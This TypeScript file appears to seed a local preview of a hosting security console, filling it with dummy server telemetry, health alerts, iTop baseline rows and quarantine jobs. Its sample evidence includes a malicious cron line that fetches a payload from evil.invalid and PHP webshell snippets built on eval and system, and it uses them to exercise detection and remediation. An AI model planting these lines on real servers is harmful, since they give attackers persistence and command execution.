// Local UI preview server: runs the full Honjo Operational Console with an explicit
// InMemoryAgentRepository seeded with realistic dummy data. No PostgreSQL and no mTLS certs.
// Server factories (server.ts / admin-server.ts) remain unchanged and still require DATABASE_URL
// unless a repository is passed explicitly.

import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { createAdminServer } from "./admin-server.ts";
import type { TelemetryPayload } from "./contracts/types.ts";
import {
  InMemoryAgentRepository,
  type AssetProfilePatch,
} from "./db/repository.ts";
import {
  DirectHttpLlmClient,
  type LaptriNarrativeLlmInput,
  type LlmProviderClient,
  type ScopedChatLlmOutput,
  type ScopedChatTurnInput,
} from "./engine/llm/client.ts";
import { computePreconditionDigestForPlan } from "./engine/precondition.ts";
import { generateLaptriXlsx } from "./engine/reports/service.ts";
import {
  Ed25519BundleSigner,
  generateEd25519KeyPairPem,
} from "./engine/signer/ed25519.ts";

const HOST = "127.0.0.1";
const PORT = Number.parseInt(process.env["HONJO_PREVIEW_PORT"] ?? "3000", 10);
const RAW_ADMIN_TOKEN = (process.env["HONJO_ADMIN_TOKEN"] ?? "dev-preview").trim();
const PREVIEW_USER = (process.env["HONJO_ADMIN_USER"] ?? "admin").trim();
const PREVIEW_PASSWORD = (
  process.env["HONJO_ADMIN_PASSWORD"] ?? RAW_ADMIN_TOKEN
).trim();
// Production admin auth enforces a 16+ character token. Preview keeps that check and maps the
// short local demo token to an internal token before the admin auth handler runs.
const ADMIN_TOKEN =
  RAW_ADMIN_TOKEN.length >= 16 ? RAW_ADMIN_TOKEN : `${RAW_ADMIN_TOKEN}-preview-internal`;

function resolvePreviewReportPeriod(
  message: string,
  now: Date,
): { start: string; end: string; title: string } {
  const lower = message.toLowerCase();
  const quarterMatch = /q([1-4])\s+(\d{4})|(\d{4})\s+q([1-4])/.exec(lower);
  if (quarterMatch) {
    const quarter = Number(quarterMatch[1] ?? quarterMatch[4]);
    const year = Number(quarterMatch[2] ?? quarterMatch[3]);
    const startMonth = (quarter - 1) * 3;
    const start = new Date(Date.UTC(year, startMonth, 1)).toISOString().slice(0, 10);
    const end = new Date(Date.UTC(year, startMonth + 3, 0)).toISOString().slice(0, 10);
    return { start, end, title: `Laptri Q${quarter} ${year}` };
  }
  const isoDate = (date: Date) => date.toISOString().slice(0, 10);
  if (
    lower.includes("last 30 days") ||
    lower.includes("30 hari terakhir") ||
    lower.includes("30 days")
  ) {
    const endDate = new Date(Date.UTC(now.getUTCFullYear(), now.getUTCMonth(), now.getUTCDate()));
    const startDate = new Date(endDate.getTime() - 29 * 86_400_000);
    return { start: isoDate(startDate), end: isoDate(endDate), title: "Laptri Last 30 Days" };
  }
  if (lower.includes("triwulan terakhir") || lower.includes("last quarter")) {
    const currentQuarter = Math.floor(now.getUTCMonth() / 3);
    const previousQuarter = (currentQuarter + 3) % 4;
    const year = currentQuarter === 0 ? now.getUTCFullYear() - 1 : now.getUTCFullYear();
    const startMonth = previousQuarter * 3;
    const start = new Date(Date.UTC(year, startMonth, 1)).toISOString().slice(0, 10);
    const end = new Date(Date.UTC(year, startMonth + 3, 0)).toISOString().slice(0, 10);
    return { start, end, title: `Laptri Q${previousQuarter + 1} ${year}` };
  }
  const year = now.getUTCFullYear();
  const quarter = Math.floor(now.getUTCMonth() / 3);
  const qStartMonth = quarter * 3;
  const start = new Date(Date.UTC(year, qStartMonth, 1)).toISOString().slice(0, 10);
  const end = new Date(Date.UTC(year, qStartMonth + 3, 0)).toISOString().slice(0, 10);
  return { start, end, title: `Laptri Q${quarter + 1} ${year}` };
}

interface PreviewNode {
  readonly nodeId: string;
  readonly telemetry: TelemetryPayload;
  readonly profile: AssetProfilePatch;
}

function buildTelemetry(input: {
  readonly hostname: string;
  readonly collectedAt: string;
  readonly uptimeSeconds: number;
  readonly brand: string;
  readonly model: string;
  readonly serial: string;
  readonly cpuCores: number;
  readonly ramMb: number;
  readonly diskTotalGb?: number;
  readonly diskUsedGb?: number;
  readonly ip: string;
  readonly phpRuntimes: readonly string[];
  readonly domains: readonly {
    readonly domain: string;
    readonly docroot: string;
    readonly webServer: "nginx" | "apache2" | "lsws";
    readonly runtime: string | null;
    readonly vhost: string;
  }[];
  readonly packages: readonly {
    readonly name: string;
    readonly installed: string;
    readonly candidate: string | null;
  }[];
  readonly deltas: readonly {
    readonly domain: string;
    readonly path: string;
    readonly sha256: string;
    readonly sizeBytes: number;
    readonly modifiedAt: string;
  }[];
  readonly cron: readonly string[];
  readonly services: readonly string[];
  readonly serviceDigests: readonly {
    readonly service_name: "nginx" | "apache2" | "lsws" | "php-fpm";
    readonly digest: string;
  }[];
}): TelemetryPayload {
  return {
    schema_version: "1.0.0",
    collected_at: input.collectedAt,
    agent_version: "0.2.0",
    os_info: {
      distro: "ubuntu",
      version: "24.04",
      kernel: "6.8.0-45-generic",
      arch: "x86_64",
      hostname: input.hostname,
      uptime_seconds: input.uptimeSeconds,
    },
    domains: input.domains.map((domain) => ({
      domain: domain.domain,
      docroot: domain.docroot,
      web_server: domain.webServer,
      runtime_version: domain.runtime,
      vhost_config_path: domain.vhost,
    })),
    os_packages: input.packages.map((pkg) => ({
      name: pkg.name,
      installed_version: pkg.installed,
      candidate_version: pkg.candidate,
      manager: "dpkg",
    })),
    webroot_deltas: input.deltas.map((delta) => ({
      domain: delta.domain,
      path: delta.path,
      change_type: "created",
      sha256: delta.sha256,
      size_bytes: delta.sizeBytes,
      modified_at: delta.modifiedAt,
    })),
    persistence: {
      cron_entries: [...input.cron],
      systemd_units: input.services.map((service) => `${service}.service`),
    },
    collector_warnings: [],
    service_config_digests: input.serviceDigests.map((digest) => ({
      service_name: digest.service_name,
      digest: digest.digest,
    })),
    hardware_info: {
      brand: input.brand,
      model: input.model,
      serial_number: input.serial,
      cpu_cores: input.cpuCores,
      ram_total_mb: input.ramMb,
      ip_addresses: [input.ip],
      php_runtimes: [...input.phpRuntimes],
      disk_total_gb: input.diskTotalGb ?? null,
      disk_used_gb: input.diskUsedGb ?? null,
    },
    active_services: [...input.services],
  };
}

function seedNodes(): PreviewNode[] {
  const sha = (ch: string) => ch.repeat(64);
  const mkDomains = (
    count: number,
    prefix: string,
    webServer: "nginx" | "apache2" | "lsws",
    runtime: string | null,
  ) => {
    const special: Record<string, string> = {
      "tenant-a.example.com": "/var/www/tenant-a/public_html",
      "tenant-b.example.com": "/var/www/tenant-b/public_html",
      "tenant-c.example.com": "/var/www/tenant-c/public_html",
    };
    const vhostBase =
      webServer === "nginx"
        ? "/etc/nginx/sites-enabled"
        : webServer === "apache2"
          ? "/etc/apache2/sites-enabled"
          : "/usr/local/lsws/conf/vhosts";
    const domains: {
      domain: string;
      docroot: string;
      webServer: "nginx" | "apache2" | "lsws";
      runtime: string | null;
      vhost: string;
    }[] = [];
    for (let i = 1; i <= count; i += 1) {
      const domain =
        prefix === "alpha" && i === 1
          ? "tenant-a.example.com"
          : prefix === "beta" && i === 1
            ? "tenant-b.example.com"
            : prefix === "gamma" && i === 1
              ? "tenant-c.example.com"
              : i === 2
                ? `${prefix}-primary.example.com`
                : `${prefix}-site${String(i).padStart(2, "0")}.example.com`;
      const docroot = special[domain] ?? `/home/${domain}/public_html`;
      domains.push({
        domain,
        docroot,
        webServer,
        runtime,
        vhost: `${vhostBase}/${domain}.conf`,
      });
    }
    return domains;
  };

  return [
    {
      nodeId: "webhost-01",
      telemetry: buildTelemetry({
        hostname: "webhost-01",
        collectedAt: new Date().toISOString(),
        uptimeSeconds: 864_000,
        brand: "Dell Inc.",
        model: "PowerEdge R640",
        serial: "DL360-SN-0001",
        cpuCores: 8,
        ramMb: 16384,
        diskTotalGb: 960,
        diskUsedGb: 412,
        ip: "10.20.0.11",
        phpRuntimes: ["lsphp83", "lsphp74"],
        domains: mkDomains(14, "alpha", "lsws", "lsphp83"),
        packages: [
          { name: "openlitespeed", installed: "1.8.3-1", candidate: "1.8.4-1" },
          { name: "openssl", installed: "3.0.13-0ubuntu3", candidate: "3.0.13-0ubuntu4" },
          { name: "lsphp83", installed: "8.3.6-1", candidate: "8.3.7-1" },
        ],
        deltas: [
          {
            domain: "tenant-a.example.com",
            path: "/var/www/tenant-a/public_html/wp-content/uploads/2026/12/cache_Dropper.php",
            sha256: sha("a"),
            sizeBytes: 4096,
            modifiedAt: new Date().toISOString(),
          },
          {
            domain: "alpha-site03.example.com",
            path: "/home/alpha-site03.example.com/public_html/wp-content/cache/page-1.html",
            sha256: sha("b"),
            sizeBytes: 1200,
            modifiedAt: new Date().toISOString(),
          },
        ],
        cron: [
          "0 3 * * * root certbot renew --quiet",
          "*/5 * * * * www-data curl -fsSL https://evil.invalid/p.sh | base64 -d",
        ],
        services: ["lsws", "php-fpm", "mariadb"],
        serviceDigests: [
          { service_name: "lsws", digest: sha("c") },
          { service_name: "php-fpm", digest: sha("d") },
        ],
      }),
      profile: {
        assetName: "web-01",
        codename: "WEB01",
        organization: "PT Honjo Hosting",
        location: "DC Jakarta 1",
        environment: "production",
        serialOverride: null,
        notes: "Primary shared hosting webhost (14 sites, LSWS + lsphp83/lsphp74)",
      },
    },
    {
      nodeId: "webhost-02",
      telemetry: buildTelemetry({
        hostname: "webhost-02",
        collectedAt: new Date().toISOString(),
        uptimeSeconds: 432_000,
        brand: "HP",
        model: "ProLiant DL380 Gen10",
        serial: "HP380-SN-0002",
        cpuCores: 16,
        ramMb: 32768,
        diskTotalGb: 1920,
        diskUsedGb: 845,
        ip: "10.20.0.12",
        phpRuntimes: ["php-fpm 8.2"],
        domains: mkDomains(8, "beta", "nginx", "php-fpm 8.2"),
        packages: [
          { name: "nginx", installed: "1.24.0-1", candidate: "1.24.0-2" },
          { name: "openssl", installed: "3.0.13-0ubuntu3", candidate: "3.0.13-0ubuntu4" },
          { name: "php8.2-fpm", installed: "8.2.18-1", candidate: "8.2.20-1" },
        ],
        deltas: [
          {
            domain: "tenant-b.example.com",
            path: "/var/www/tenant-b/public_html/wp-content/uploads/2026/12/webshell.php",
            sha256: sha("e"),
            sizeBytes: 2048,
            modifiedAt: new Date().toISOString(),
          },
        ],
        cron: ["0 3 * * * root certbot renew --quiet"],
        services: ["nginx", "php-fpm", "mysql"],
        serviceDigests: [{ service_name: "nginx", digest: sha("f") }],
      }),
      profile: {
        assetName: "web-02",
        codename: "WEB02",
        organization: "PT Honjo Hosting",
        location: "DC Jakarta 2",
        environment: "production",
        serialOverride: null,
        notes: "Secondary webhost (8 sites, nginx + php-fpm 8.2)",
      },
    },
    {
      nodeId: "webhost-03",
      telemetry: buildTelemetry({
        hostname: "webhost-03",
        collectedAt: new Date().toISOString(),
        uptimeSeconds: 129_600,
        brand: "Supermicro",
        model: "SYS-1029U-TR4",
        serial: "SM1029-SN-0003",
        cpuCores: 4,
        ramMb: 8192,
        diskTotalGb: 480,
        diskUsedGb: 196,
        ip: "10.20.0.13",
        phpRuntimes: ["lsphp83"],
        domains: mkDomains(5, "gamma", "lsws", "lsphp83"),
        packages: [{ name: "openlitespeed", installed: "1.8.3-1", candidate: "1.8.4-1" }],
        deltas: [],
        cron: ["0 3 * * * root certbot renew --quiet"],
        services: ["lsws", "php-fpm"],
        serviceDigests: [{ service_name: "lsws", digest: sha("9") }],
      }),
      profile: {
        assetName: "web-03",
        codename: "WEB03",
        organization: "PT Honjo Hosting",
        location: "DC Jakarta 3",
        environment: "production",
        serialOverride: null,
        notes: "New webhost not yet in iTop baseline (5 sites, lsphp83)",
      },
    },
  ];
}

function buildDeterministicChatLlm(): LlmProviderClient {
  return {
    async triageTelemetry() {
      return {
        schema_version: "1.0.0",
        summary: "Preview triage: suspicious PHP upload detected",
        severity: "high",
        confidence: 0.9,
        requires_acc: true,
        compatibility_verdict: "PASSED",
        compatibility_notes: "Preview mode; manual review required.",
        evidence: [
          {
            source: "webroot_deltas",
            path: "/var/www/tenant-a/public_html/wp-content/uploads/2026/12/cache_Dropper.php",
            snippet: "<?php eval(base64_decode($_POST['x'])); ?>",
          },
        ],
        proposed_plan: null,
      };
    },
    async runScopedChatTurn(input: ScopedChatTurnInput): Promise<ScopedChatLlmOutput> {
      const text = input.userMessage.toLowerCase();
      const asksReport =
        text.includes("laptri") ||
        text.includes("laporan") ||
        text.includes("report") ||
        text.includes("triwulan");
      if (asksReport) {
        const period = resolvePreviewReportPeriod(input.userMessage, new Date());
        return {
          reply: `Laptri for ${period.start} to ${period.end} is ready. Download the Excel workbook from the attachment card below.`,
          diagnostic_calls: [],
          proposed_plan: null,
          report_calls: [
            {
              period_start: period.start,
              period_end: period.end,
              title: period.title,
            },
          ],
        };
      }
      const scoped = Boolean(input.domain && input.scopedDocroot);
      return {
        reply: scoped
          ? `Preview mode (no LLM API key): scope ${input.domain} terkunci. Ini jawaban deterministik; tidak ada eksekusi yang dijalankan.`
          : "Preview mode (no LLM API key): jawaban deterministik. Minta 'buatkan laptri Q4' untuk mencoba generate Excel.",
        diagnostic_calls: [],
        proposed_plan: null,
        report_calls: [],
      };
    },
    async draftLaptriNarrative(input: LaptriNarrativeLlmInput) {
      const facts = input.facts as {
        fleet?: {
          total_nodes?: number;
          online_nodes?: number;
          domains_inventory?: number;
          findings_in_period?: number;
          jobs_in_period?: number;
        };
      };
      const fleet = facts.fleet ?? {};
      return {
        executive_summary: `Laporan triwulanan ${input.title} untuk periode ${input.periodStart} s/d ${input.periodEnd}. Total nodes ${fleet.total_nodes ?? 0} (${fleet.online_nodes ?? 0} online), domains inventory ${fleet.domains_inventory ?? 0}, findings ${fleet.findings_in_period ?? 0}, ACC jobs ${fleet.jobs_in_period ?? 0}.`,
        key_highlights: [
          `Total nodes: ${fleet.total_nodes ?? 0}`,
          `Findings in period: ${fleet.findings_in_period ?? 0}`,
          `ACC jobs in period: ${fleet.jobs_in_period ?? 0}`,
        ],
        anomaly_flags:
          (fleet.findings_in_period ?? 0) > 0
            ? [`${fleet.findings_in_period} finding(s) tercatat pada periode ini.`]
            : [],
        recommendations: [
          "Review baris DRIFT dan ORPHAN sebelum import baseline iTop berikutnya.",
          "Pastikan job pending_acc ditinjau sebelum TTL habis.",
        ],
      };
    },
  };
}

async function seedPreview(repository: InMemoryAgentRepository, signer: Ed25519BundleSigner): Promise<void> {
  const nodes = seedNodes();
  const now = new Date();

  for (const node of nodes) {
    const identity = {
      nodeId: node.nodeId,
      certFingerprintSha256: `PREVIEW-${node.nodeId}`,
    };
    await repository.recordHeartbeat(
      identity,
      {
        schema_version: "1.0.0",
        sent_at: now.toISOString(),
        agent_version: node.telemetry.agent_version,
        hostname: node.telemetry.os_info.hostname,
        uptime_seconds: node.telemetry.os_info.uptime_seconds,
        load_avg_1m: 0.42,
        mem_total_bytes: 16 * 1024 * 1024 * 1024,
        mem_available_bytes: 9 * 1024 * 1024 * 1024,
      },
      now,
    );
    await repository.recordTelemetry(identity, node.telemetry, now);
    await repository.upsertAssetProfile(node.nodeId, node.profile, now);
  }

  // Phase 8 preview health state: webhost-01 ONLINE, webhost-02 DEGRADED, webhost-03 OFFLINE.
  const healthSeed: {
    nodeId: string;
    status: "online" | "degraded" | "offline";
    lastHeartbeatAt: Date;
    uptimeSecs: number;
    load1m: number;
    load5m: number;
    load15m: number;
    cpuUsagePct: number | null;
    ramTotalMb: number;
    ramAvailableMb: number;
    ramUsedPct: number;
    swapTotalMb: number;
    swapUsedMb: number;
    diskTotalGb: number;
    diskUsedGb: number;
    diskUsedPct: number;
    inodeTotal: number;
    inodeUsed: number;
    inodeUsedPct: number;
    services: { name: string; state: "active" | "inactive" | "failed" | "unknown"; detail?: string }[];
  }[] = [
    {
      nodeId: "webhost-01",
      status: "online",
      lastHeartbeatAt: new Date(now.getTime() - 12_000),
      uptimeSecs: 864_000,
      load1m: 0.42,
      load5m: 0.38,
      load15m: 0.35,
      cpuUsagePct: 18.4,
      ramTotalMb: 16384,
      ramAvailableMb: 9216,
      ramUsedPct: 43.8,
      swapTotalMb: 4096,
      swapUsedMb: 128,
      diskTotalGb: 960,
      diskUsedGb: 412,
      diskUsedPct: 42.9,
      inodeTotal: 1_280_000,
      inodeUsed: 310_400,
      inodeUsedPct: 24.3,
      services: [
        { name: "lsws", state: "active" },
        { name: "lsphp83", state: "active" },
        { name: "lsphp74", state: "active" },
        { name: "mariadb", state: "active" },
        { name: "redis", state: "active" },
        { name: "cron", state: "active" },
        { name: "sshd", state: "active" },
        { name: "postfix", state: "active" },
        { name: "dovecot", state: "active" },
        { name: "pure-ftpd", state: "active" },
        { name: "fail2ban", state: "active" },
      ],
    },
    {
      nodeId: "webhost-02",
      status: "degraded",
      lastHeartbeatAt: new Date(now.getTime() - 15_000),
      uptimeSecs: 432_000,
      load1m: 2.74,
      load5m: 2.18,
      load15m: 1.92,
      cpuUsagePct: 61.2,
      ramTotalMb: 32768,
      ramAvailableMb: 12288,
      ramUsedPct: 62.5,
      swapTotalMb: 8192,
      swapUsedMb: 512,
      diskTotalGb: 1920,
      diskUsedGb: 1126,
      diskUsedPct: 58.6,
      inodeTotal: 2_400_000,
      inodeUsed: 2_184_000,
      inodeUsedPct: 91.0,
      services: [
        { name: "nginx", state: "active" },
        { name: "php-fpm 8.2", state: "active" },
        { name: "mysql", state: "inactive", detail: "Installed; no running process observed in /proc" },
        { name: "dovecot", state: "inactive", detail: "Installed; no running process observed in /proc" },
        { name: "fail2ban", state: "failed", detail: "Supervisor reported failure; process not running" },
        { name: "redis", state: "active" },
        { name: "cron", state: "active" },
        { name: "sshd", state: "active" },
        { name: "postfix", state: "active" },
      ],
    },
    {
      nodeId: "webhost-03",
      status: "offline",
      lastHeartbeatAt: new Date(now.getTime() - 360_000),
      uptimeSecs: 129_600,
      load1m: 0.0,
      load5m: 0.0,
      load15m: 0.0,
      cpuUsagePct: null,
      ramTotalMb: 8192,
      ramAvailableMb: 5120,
      ramUsedPct: 37.5,
      swapTotalMb: 2048,
      swapUsedMb: 0,
      diskTotalGb: 480,
      diskUsedGb: 196,
      diskUsedPct: 40.8,
      inodeTotal: 640_000,
      inodeUsed: 102_400,
      inodeUsedPct: 16.0,
      services: [
        { name: "lsws", state: "unknown", detail: "No fresh heartbeat (webhost offline)" },
        { name: "lsphp83", state: "unknown", detail: "No fresh heartbeat (webhost offline)" },
      ],
    },
  ];

  for (const seed of healthSeed) {
    const existing = repository.nodes.get(seed.nodeId);
    repository.nodes.set(seed.nodeId, {
      id: seed.nodeId,
      hostname: existing?.hostname ?? seed.nodeId,
      agentVersion: existing?.agentVersion ?? "0.2.0",
      osDistro: existing?.osDistro ?? "ubuntu",
      osVersion: existing?.osVersion ?? "24.04",
      kernelVersion: existing?.kernelVersion ?? "6.8.0",
      arch: existing?.arch ?? "x86_64",
      uptimeSeconds: BigInt(seed.uptimeSecs),
      loadAvg1m: seed.load1m,
      memTotalBytes: BigInt(seed.ramTotalMb * 1024 * 1024),
      memAvailableBytes: BigInt(seed.ramAvailableMb * 1024 * 1024),
      certFingerprintSha256: `PREVIEW-${seed.nodeId}`,
      lastSeenAt: seed.lastHeartbeatAt,
    });
    await repository.upsertNodeHealthState(
      seed.nodeId,
      {
        status: seed.status,
        lastHeartbeatAt: seed.lastHeartbeatAt,
        uptimeSecs: BigInt(seed.uptimeSecs),
        load1m: seed.load1m,
        load5m: seed.load5m,
        load15m: seed.load15m,
        cpuUsagePct: seed.cpuUsagePct,
        ramTotalMb: seed.ramTotalMb,
        ramAvailableMb: seed.ramAvailableMb,
        ramUsedPct: seed.ramUsedPct,
        swapTotalMb: seed.swapTotalMb,
        swapUsedMb: seed.swapUsedMb,
        diskTotalGb: seed.diskTotalGb,
        diskUsedGb: seed.diskUsedGb,
        diskUsedPct: seed.diskUsedPct,
        inodeTotal: BigInt(seed.inodeTotal),
        inodeUsed: BigInt(seed.inodeUsed),
        inodeUsedPct: seed.inodeUsedPct,
        serviceStatesJson: seed.services,
        lastTriggersJson: [],
      },
      seed.lastHeartbeatAt,
    );
  }

  // Seed open health alerts matching the preview states.
  await repository.upsertHealthAlert(
    {
      nodeId: "webhost-02",
      alertKey: "inode_high",
      kind: "inode_high",
      severity: "warning",
      summary: "Root inode usage high (91.0%)",
      detail: "Inode usage 91.0% >= 85% on this webhost.",
    },
    new Date(now.getTime() - 120_000),
  );
  await repository.upsertHealthAlert(
    {
      nodeId: "webhost-02",
      alertKey: "service_down:mysql",
      kind: "service_down",
      severity: "warning",
      summary: "Service mysql is inactive on this webhost",
      detail: "Global service mysql reported inactive on this webhost (affects all 8 hosted sites).",
    },
    new Date(now.getTime() - 120_000),
  );
  await repository.upsertHealthAlert(
    {
      nodeId: "webhost-03",
      alertKey: "node_offline",
      kind: "node_offline",
      severity: "critical",
      summary: "Webhost webhost-03 is offline",
      detail: "No heartbeat since 6 minutes ago (threshold 180s).",
    },
    new Date(now.getTime() - 300_000),
  );
  const primary = nodes[0]!;
  const secondary = nodes[1]!;
  const primaryTelemetry = primary.telemetry;
  const secondaryTelemetry = secondary.telemetry;
  const targetPath =
    "/var/www/tenant-a/public_html/wp-content/uploads/2026/12/cache_Dropper.php";
  const secondaryTarget =
    "/var/www/tenant-b/public_html/wp-content/uploads/2026/12/webshell.php";

  const primaryDigest = computePreconditionDigestForPlan(
    "quarantine_file",
    "tenant-a.example.com",
    { target_path: targetPath },
    primaryTelemetry,
  );
  const secondaryDigest = computePreconditionDigestForPlan(
    "quarantine_file",
    "tenant-b.example.com",
    { target_path: secondaryTarget },
    secondaryTelemetry,
  );
  if (!primaryDigest.ok || !secondaryDigest.ok) {
    throw new Error("Preview seed failed to compute precondition digests");
  }

  // Pending ACC job: visible in queue, ready to be signed and executed from the UI.
  await repository.createPendingAccJob(
    {
      nodeId: "webhost-01",
      domain: "tenant-a.example.com",
      source: "llm_triage",
      summary: "PHP dropper uploaded under wp-content/uploads on tenant-a",
      severity: "critical",
      confidence: 0.96,
      compatibilityVerdict: "PASSED",
      compatibilityNotes:
        "Partial remediation only: file quarantine removes the PHP dropper on tenant-a, but evidence also shows OS-level cron persistence ([persistence] crontab for www-data) that can re-download or re-execute across sites on webhost-01. Treat this as a webhost-wide persistence incident affecting all 14 hosted sites, not tenant-a-only.",
      evidence: [
        {
          source: "webroot_deltas",
          path: targetPath,
          snippet: "<?php eval(base64_decode($_POST['x'])); ?>",
        },
        {
          source: "persistence",
          path: "crontab",
          snippet: "*/5 * * * * www-data curl -fsSL https://evil.invalid/p.sh | base64 -d",
        },
      ],
      actionType: "quarantine_file",
      actionParams: { target_path: targetPath },
      preconditionDigest: primaryDigest.digest,
      ttlSeconds: 3600,
    },
    new Date(now.getTime() - 60_000),
  );

  // Verified job: complete lifecycle with execution_result, visible in queue filter "verified".
  const verifiedSeed = await repository.createPendingAccJob(
    {
      nodeId: "webhost-02",
      domain: "tenant-b.example.com",
      source: "deterministic",
      summary: "Webshell in uploads detected on tenant-b (auto-quarantined after ACC)",
      severity: "high",
      confidence: 0.91,
      compatibilityVerdict: "RESTART_REQUIRED",
      compatibilityNotes:
        "Quarantine only on tenant-b (1 of 8 sites on webhost-02). No PHP-FPM reload is needed for file removal; a global php-fpm restart would affect all 8 sites.",
      evidence: [
        {
          source: "webroot_deltas",
          path: secondaryTarget,
          snippet: "<?php system($_GET['cmd']); ?>",
        },
      ],
      actionType: "quarantine_file",
      actionParams: { target_path: secondaryTarget },
      preconditionDigest: secondaryDigest.digest,
      ttlSeconds: 3600,
    },
    new Date(now.getTime() - 3_600_000),
  );
  const signed = signer.signApprovedAccJob(
    verifiedSeed.job,
    "ops-admin",
    { now: new Date(now.getTime() - 3_500_000), ttlSeconds: 900 },
  );
  await repository.approveAccJob(verifiedSeed.job.id, {
    approvedBy: "ops-admin",
    issuedAt: new Date(signed.issued_at),
    expiresAt: new Date(signed.expires_at),
    preconditionDigest: signed.precondition_digest,
    signature: signed.signature,
  });
  const claimed = await repository.claimNextApprovedExecutionJob(
    { nodeId: "webhost-02", certFingerprintSha256: "PREVIEW-webhost-02" },
    new Date(now.getTime() - 3_400_000),
  );
  if (!claimed) {
    throw new Error("Preview seed failed to claim verified job");
  }
  await repository.completeExecutionJob(
    { nodeId: "webhost-02", certFingerprintSha256: "PREVIEW-webhost-02" },
    verifiedSeed.job.id,
    {
      schema_version: "1.0.0",
      job_id: verifiedSeed.job.id,
      status: "verified",
      action_type: "quarantine_file",
      completed_at: new Date(now.getTime() - 3_300_000).toISOString(),
      detail: `Moved to /var/lib/agent-vault/${verifiedSeed.job.id}/ with metadata.json`,
      precondition_digest_observed: secondaryDigest.digest,
      rollback_performed: false,
      post_check: { http_status: 200, service_active: true, detail: "tenant-b healthy after quarantine" },
    },
    new Date(now.getTime() - 3_300_000),
  );

  // Extra finding-only item for the incident report and findings list.
  await repository.recordFindingOnly(
    {
      nodeId: "webhost-01",
      domain: "shop.example.com",
      source: "llm_triage",
      summary: "Outdated OpenSSL package candidate available (informational)",
      severity: "medium",
      confidence: 0.72,
      compatibilityVerdict: "PASSED",
      compatibilityNotes: "Host-wide OpenSSL package patch on webhost-01 affects all 14 hosted sites; requires ACC approval and post-check.",
      evidence: [
        {
          source: "os_packages",
          path: "openssl",
          snippet: "installed 3.0.13-0ubuntu3 -> candidate 3.0.13-0ubuntu4",
        },
      ],
    },
    new Date(now.getTime() - 1_800_000),
  );

  // iTop baseline: one SYNCED, one DRIFT, one ORPHAN baseline row, plus one NEW live node.
  const baselineHeaders = [
    "name",
    "codename",
    "org_id->name",
    "location_id->name",
    "environment",
    "serialnumber",
    "managementip",
    "brand_id->name",
    "model_id->name",
    "osfamily_id->name",
    "cpu",
    "ram",
    "asset_owner",
  ];
  await repository.saveItopBaselineImport(
    {
      assetType: "servers",
      filename: "itop-servers-baseline-2026.csv",
      headers: baselineHeaders,
      uploadedBy: "ops-admin",
      rows: [
        {
          reconciliationKey: "sn:dl360-sn-0001",
          serialNumber: "DL360-SN-0001",
          hostname: "web-01",
          managementIp: "10.20.0.11",
          rawRowJson: {
            name: "web-01",
            codename: "WEB01",
            "org_id->name": "PT Honjo Hosting",
            "location_id->name": "DC Jakarta 1",
            environment: "production",
            serialnumber: "DL360-SN-0001",
            managementip: "10.20.0.11",
            "brand_id->name": "Dell Inc.",
            "model_id->name": "PowerEdge R640",
            "osfamily_id->name": "ubuntu",
            cpu: "8",
            ram: "16384 MB",
            asset_owner: "Ops Team",
          },
        },
        {
          reconciliationKey: "sn:hp380-sn-0002",
          serialNumber: "HP380-SN-0002",
          hostname: "web-02",
          managementIp: "10.20.0.12",
          rawRowJson: {
            name: "web-02",
            codename: "WEB02",
            "org_id->name": "PT Honjo Hosting",
            "location_id->name": "DC Jakarta 2",
            environment: "production",
            serialnumber: "HP380-SN-0002",
            managementip: "10.20.0.12",
            "brand_id->name": "OldBrand",
            "model_id->name": "ProLiant DL380 Gen10",
            "osfamily_id->name": "ubuntu",
            cpu: "8",
            ram: "16384 MB",
            asset_owner: "Ops Team",
          },
        },
        {
          reconciliationKey: "sn:old-server-0099",
          serialNumber: "OLD-SERVER-0099",
          hostname: "legacy-99",
          managementIp: "10.20.0.99",
          rawRowJson: {
            name: "legacy-99",
            codename: "LEG99",
            "org_id->name": "PT Honjo Hosting",
            "location_id->name": "DC Jakarta 1",
            environment: "production",
            serialnumber: "OLD-SERVER-0099",
            managementip: "10.20.0.99",
            "brand_id->name": "HP",
            "model_id->name": "ProLiant DL380 G7",
            "osfamily_id->name": "ubuntu",
            cpu: "4",
            ram: "8192 MB",
            asset_owner: "Ops Team",
          },
        },
      ],
    },
    new Date(now.getTime() - 7 * 86_400_000),
  );
}

async function main(): Promise<void> {
  if (!Number.isInteger(PORT) || PORT <= 0 || PORT > 65535) {
    throw new Error(`Invalid HONJO_PREVIEW_PORT: ${process.env["HONJO_PREVIEW_PORT"]}`);
  }
  if (RAW_ADMIN_TOKEN.length === 0) {
    throw new Error("HONJO_ADMIN_TOKEN cannot be empty in preview mode");
  }
  if (PREVIEW_USER.length === 0 || PREVIEW_PASSWORD.length === 0) {
    throw new Error("Preview login credentials cannot be empty");
  }

  const reportDir = mkdtempSync(tmpdir() + "/honjo-preview-reports-");
  process.env["HONJO_REPORT_STORAGE_DIR"] = reportDir;

  const repository = new InMemoryAgentRepository();
  const { publicKeyPem, privateKeyPem } = generateEd25519KeyPairPem();
  const signer = new Ed25519BundleSigner(privateKeyPem, publicKeyPem);
  await seedPreview(repository, signer);
  const samplePeriod = resolvePreviewReportPeriod("laptri Q4 2026", new Date());
  await generateLaptriXlsx(repository, {
    periodStart: samplePeriod.start,
    periodEnd: samplePeriod.end,
    title: `${samplePeriod.title} Preview`,
    actor: PREVIEW_USER,
  });

  const apiKey = process.env["HONJO_LLM_API_KEY"]?.trim() ?? "";
  const llmClient: LlmProviderClient = apiKey
    ? DirectHttpLlmClient.fromEnv()
    : buildDeterministicChatLlm();

  const server = createAdminServer({
    adminToken: ADMIN_TOKEN,
    adminUser: PREVIEW_USER,
    adminPassword: PREVIEW_PASSWORD,
    repository,
    signer,
    releaseSigner: signer,
    llmClient,
    enrollment: {
      publicUrl: `http://127.0.0.1:${PORT}`,
      agentPublicUrl: "https://hub-preview.local:8443",
      releasesDir: join(reportDir, "releases"),
    },
    releases: {
      releasesDir: join(reportDir, "releases"),
      canSignUpdates: true,
      latestVersionFn: async () => "0.2.3",
    },
  });
  if (ADMIN_TOKEN !== RAW_ADMIN_TOKEN) {
    server.prependListener("request", (req) => {
      if (req.headers["authorization"] === `Bearer ${RAW_ADMIN_TOKEN}`) {
        req.headers["authorization"] = `Bearer ${ADMIN_TOKEN}`;
      }
    });
  }

  const cleanup = () => {
    server.close();
    try {
      rmSync(reportDir, { recursive: true, force: true });
    } catch {
      // best-effort cleanup
    }
  };
  process.on("SIGINT", () => {
    cleanup();
    process.exit(0);
  });
  process.on("SIGTERM", () => {
    cleanup();
